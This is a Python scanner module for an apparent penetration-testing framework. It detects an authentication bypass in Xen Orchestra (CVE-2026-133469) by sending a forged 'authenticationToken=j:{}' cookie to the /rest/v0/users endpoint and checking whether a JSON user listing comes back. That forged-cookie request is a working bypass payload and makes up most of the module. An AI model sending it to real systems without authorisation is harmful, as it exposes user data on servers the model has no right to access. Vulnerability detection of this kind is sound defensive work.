#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Xen Orchestra REST auth bypass via malformed authenticationToken (CVE-2026-133469)."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Scanner, Http_client):
    __info__ = {
        "name": "Xen Orchestra CVE-2026-133469 authentication bypass detect",
        "description": (
            "Detects CVE-2026-133469: crafted authenticationToken cookie (j:{}) "
            "returns unauthenticated /rest/v0/users listing on vulnerable XO builds."
        ),
        "author": ["KittySploit Team"],
        "severity": "critical",
        "cve": "CVE-2026-133469",
        "references": [
            "https://docs.vates.tech/security-advisories/advisories/2026/vates-sa-2026-062/",
            "https://nvd.nist.gov/vuln/detail/CVE-2026-133469",
        ],
        "tags": ["web", "scanner", "xen-orchestra", "auth-bypass", "cve-2026-133469", "kev"],
        "agent": {
            "risk": "active",
            "effects": ["network_probe"],
            "expected_requests": 2,
            "reversible": True,
            "approval_required": True,
            "produces": ["risk_signals", "exploit_paths"],
        },
    }

    def _xo_surface(self) -> bool:
        r = self.http_request("GET", "/", allow_redirects=True)
        if not r or int(r.status_code or 0) not in (200, 302):
            return False
        blob = (r.text or "").lower() + str(r.headers).lower()
        return any(
            s in blob
            for s in ("xen orchestra", "xo-server", "xo-web", "/signin")
        )

    def run(self):
        if not self._xo_surface():
            return False
        r = self.http_request(
            "GET",
            "/rest/v0/users",
            headers={
                "Cookie": "authenticationToken=j:{}",
                "Accept": "application/json",
            },
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            return False
        ct = str(r.headers.get("Content-Type", "")).lower()
        body = r.text or ""
        if "json" not in ct or "/rest/v0/users/" not in body:
            return False
        self.set_info(
            severity="critical",
            cve="CVE-2026-133469",
            reason="Xen Orchestra users API reachable with forged authenticationToken",
            confidence="high",
        )
        return True